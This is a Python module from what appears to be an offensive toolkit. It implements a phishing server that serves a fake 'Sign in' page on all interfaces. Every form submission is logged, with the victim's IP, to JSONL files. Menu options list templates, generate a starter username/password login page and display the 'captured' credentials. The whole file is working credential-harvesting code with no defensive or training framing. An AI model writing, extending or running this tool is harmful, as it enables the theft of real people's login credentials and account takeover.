import os
import json
import threading
from datetime import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import questionary
from core.utils import console

ROOT = Path(__file__).resolve().parent.parent
TEMPLATES_DIR = ROOT / "templates"
LOGS_DIR = ROOT / "logs"


# --- custom handler that logs POSTed credentials ---------------------------
class PhishHandler(BaseHTTPRequestHandler):
    template_file: Path = None
    log_file: Path = None

    def do_GET(self):
        try:
            body = self.template_file.read_bytes()
        except FileNotFoundError:
            self.send_error(404, "Template not found")
            return
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        data = self.rfile.read(length).decode("utf-8", errors="ignore")
        entry = {
            "time": datetime.now().isoformat(timespec="seconds"),
            "client": self.client_address[0],
            "path": self.path,
            "body": data,
        }
        with self.log_file.open("a", encoding="utf-8") as f:
            f.write(json.dumps(entry) + "\n")
        console.print(f"[green]Captured from {self.client_address[0]}:[/green] {data}")
        # redirect back or show thank-you
        self.send_response(302)
        self.send_header("Location", "/")
        self.end_headers()

    def log_message(self, *args, **kwargs):
        pass   # silence default HTTP logs


# --- menu ------------------------------------------------------------------
def menu():
    action = questionary.select(
        "Phishing:",
        choices=[
            "Serve template (capture credentials)",
            "List templates",
            "Show captured logs",
            "Create starter template",
            "Back",
        ],
    ).ask()

    if action == "Serve template (capture credentials)":
        serve_template()
    elif action == "List templates":
        list_templates()
    elif action == "Show captured logs":
        show_logs()
    elif action == "Create starter template":
        create_starter_template()


def list_templates():
    TEMPLATES_DIR.mkdir(exist_ok=True)
    files = sorted(p.name for p in TEMPLATES_DIR.iterdir() if p.suffix in (".html", ".htm"))
    if not files:
        console.print("[yellow]No templates yet. Use 'Create starter template'.[/yellow]")
    else:
        for f in files:
            console.print(f"  • {f}")


def create_starter_template():
    TEMPLATES_DIR.mkdir(exist_ok=True)
    name = questionary.text("Filename:", default="login.html").ask()
    path = TEMPLATES_DIR / name
    path.write_text("""<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>Sign in</title></head>
<body style="font-family:sans-serif;text-align:center;margin-top:80px;">
  <h2>Sign in</h2>
  <form method="POST" action="/">
    <input name="username" placeholder="Username" required><br><br>
    <input name="password" type="password" placeholder="Password" required><br><br>
    <button type="submit">Log in</button>
  </form>
</body>
</html>
""", encoding="utf-8")
    console.print(f"[green]Template saved: {path}[/green]")


def serve_template():
    list_templates()
    name = questionary.text("Template filename:", default="login.html").ask()
    if not name:
        return
    template_path = TEMPLATES_DIR / name
    if not template_path.exists():
        console.print(f"[red]Not found: {template_path}[/red]")
        return

    port = int(questionary.text("Port:", default="8080").ask())
    LOGS_DIR.mkdir(exist_ok=True)
    log_file = LOGS_DIR / f"phishing_{datetime.now():%Y%m%d_%H%M%S}.jsonl"

    PhishHandler.template_file = template_path
    PhishHandler.log_file = log_file

    server = HTTPServer(("0.0.0.0", port), PhishHandler)
    console.print(f"[green]Serving {name} on http://0.0.0.0:{port}[/green]")
    console.print(f"[dim]Logs → {log_file}   (Ctrl+C to stop)[/dim]")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        console.print("\n[yellow]Server stopped.[/yellow]")
    finally:
        server.server_close()


def show_logs():
    LOGS_DIR.mkdir(exist_ok=True)
    files = sorted(LOGS_DIR.glob("*.jsonl"))
    if not files:
        console.print("[yellow]No captured logs yet.[/yellow]")
        return
    choice = questionary.select(
        "Which log?",
        choices=[f.name for f in files] + ["Back"],
    ).ask()
    if choice == "Back" or not choice:
        return
    path = LOGS_DIR / choice
    for line in path.read_text(encoding="utf-8").splitlines():
        try:
            entry = json.loads(line)
            console.print(
                f"[cyan]{entry['time']}[/cyan] "
                f"[green]{entry['client']}[/green] "
                f"{entry['body']}"
            )
        except json.JSONDecodeError:
            console.print(line)

